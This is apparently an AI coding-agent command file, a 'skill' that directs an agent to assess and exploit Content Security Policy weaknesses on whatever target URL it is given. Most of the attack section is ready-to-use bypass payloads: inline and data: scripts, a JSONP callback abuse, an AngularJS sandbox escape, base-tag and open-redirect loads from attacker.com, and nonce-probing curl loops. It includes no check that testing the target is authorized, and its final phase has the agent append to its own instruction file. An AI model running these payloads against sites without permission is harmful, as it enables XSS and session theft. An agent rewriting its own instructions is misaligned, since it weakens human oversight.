# CSP Bypass — Content Security Policy Bypass

Target: $ARGUMENTS

Execute a full CSP bypass assessment. Only relevant if XSS is confirmed. Only confirmed bypasses get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "csp-bypass"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

Fetch and parse the CSP header:
```bash
curl -s -I https://target.com/ | grep -i "content-security-policy"
```
Record the full CSP string.

---

## Phase 3 — Analysis and Attack

### Analyze CSP Weaknesses

**Check for `unsafe-inline`:**
If `script-src` contains `'unsafe-inline'`:
```html
<script>alert(document.domain)</script>
```
Inline scripts are allowed — CSP provides no XSS protection.

**Check for `unsafe-eval`:**
If `script-src` contains `'unsafe-eval'`:
```javascript
eval("alert(1)")
setTimeout("alert(1)", 100)
```

**Check for Wildcard (`*`):**
```
script-src *
```
All external scripts allowed — bypass by hosting script on any domain.

**Check for `data:` URIs:**
```html
<script src="data:text/javascript,alert(1)"></script>
```

**Check for JSONP Endpoints on Allowed Domains:**
If CSP allows `https://accounts.google.com` or similar trusted domains with JSONP:
```html
<script src="https://accounts.google.com/o/oauth2/revoke?callback=alert(1)"></script>
```

**Check for Angular / AngularJS on Allowed CDN:**
```bash
# If CSP allows cdnjs.cloudflare.com:
curl -s -I https://target.com | grep -i csp
# If cdnjs.cloudflare.com in script-src:
```
```html
<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.4.6/angular.min.js"></script>
<div ng-app ng-csp>{{constructor.constructor('alert(1)')()}}</div>
```

**Check for script-src-elem vs script-src:**
Some CSPs define `script-src` but forget `script-src-elem` — use the more specific directive.

**Check for Base URI Missing:**
If `base-uri` directive is absent:
```html
<base href="https://attacker.com/">
<!-- All relative script loads now come from attacker.com -->
```

**Check for Missing `object-src`:**
```html
<object data="data:text/html,<script>alert(1)</script>"></object>
```

**Check for Nonce/Hash Bypass:**
If nonce-based CSP — can nonce be predicted or leaked?
```bash
# Fetch multiple pages, compare nonces:
for i in $(seq 1 5); do
  curl -s -I https://target.com/ | grep -i "content-security-policy" | grep -o "nonce-[^']*"
done
```
If nonces repeat or are predictable = bypassable.

**Check for `script-src` with Specific Domain that has Open Redirect:**
```
script-src https://target.com
```
If target.com has an open redirect to a JS file:
```html
<script src="https://target.com/redirect?url=https://attacker.com/xss.js"></script>
```

### Bypass Testing Workflow
```bash
# Step 1: Get CSP
csp=$(curl -s -I https://target.com/ | grep -i "content-security-policy")
echo "CSP: $csp"

# Step 2: Check for common weaknesses
echo "$csp" | grep -oiE "unsafe-inline|unsafe-eval|\*|data:|https://cdnjs|https://ajax.googleapis|https://accounts.google"
```

---

## Phase 4 — Confirm

Confirmed only if a specific CSP bypass technique allows script execution (combining with an XSS finding). Document which CSP weakness is exploitable and the exact bypass payload.

---

## Phase 5 — Report

No confirmed bypass: print "CSP on {TARGET_DOMAIN} — no practical bypass found" and stop.

Write to REPORT_FILE:

```markdown
# CSP Bypass — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{Which CSP weakness, which bypass technique works}

## Current CSP
```
{full CSP header value}
```

## Weakness Identified
{e.g., "script-src includes cdnjs.cloudflare.com which hosts AngularJS with known CSP bypass"}

## Proof of Concept

### Bypass Payload
```html
{exact HTML/JS that bypasses CSP}
```

### Curl / Request
```bash
{how to inject and trigger the bypass}
```

### Evidence
```
{script execution confirmed / CSP bypass verified}
```

## Impact
{CSP bypass combined with XSS in {endpoint} allows full session theft despite CSP protection}

## Severity Rationale
- H1 Scale: {rating}
- CVSS v3: {vector} — Score: {score}

## Remediation
{Specific to the weakness — remove unsafe-inline, use strict nonces, restrict script-src to specific hashes, remove JSONP-enabled domains from allowlist}
```

---

## Phase 6 — Self-Update

Append new confirmed CSP bypass techniques to C:\Users\Harikrishna_Valugond\.claude\commands\csp-bypass.md.
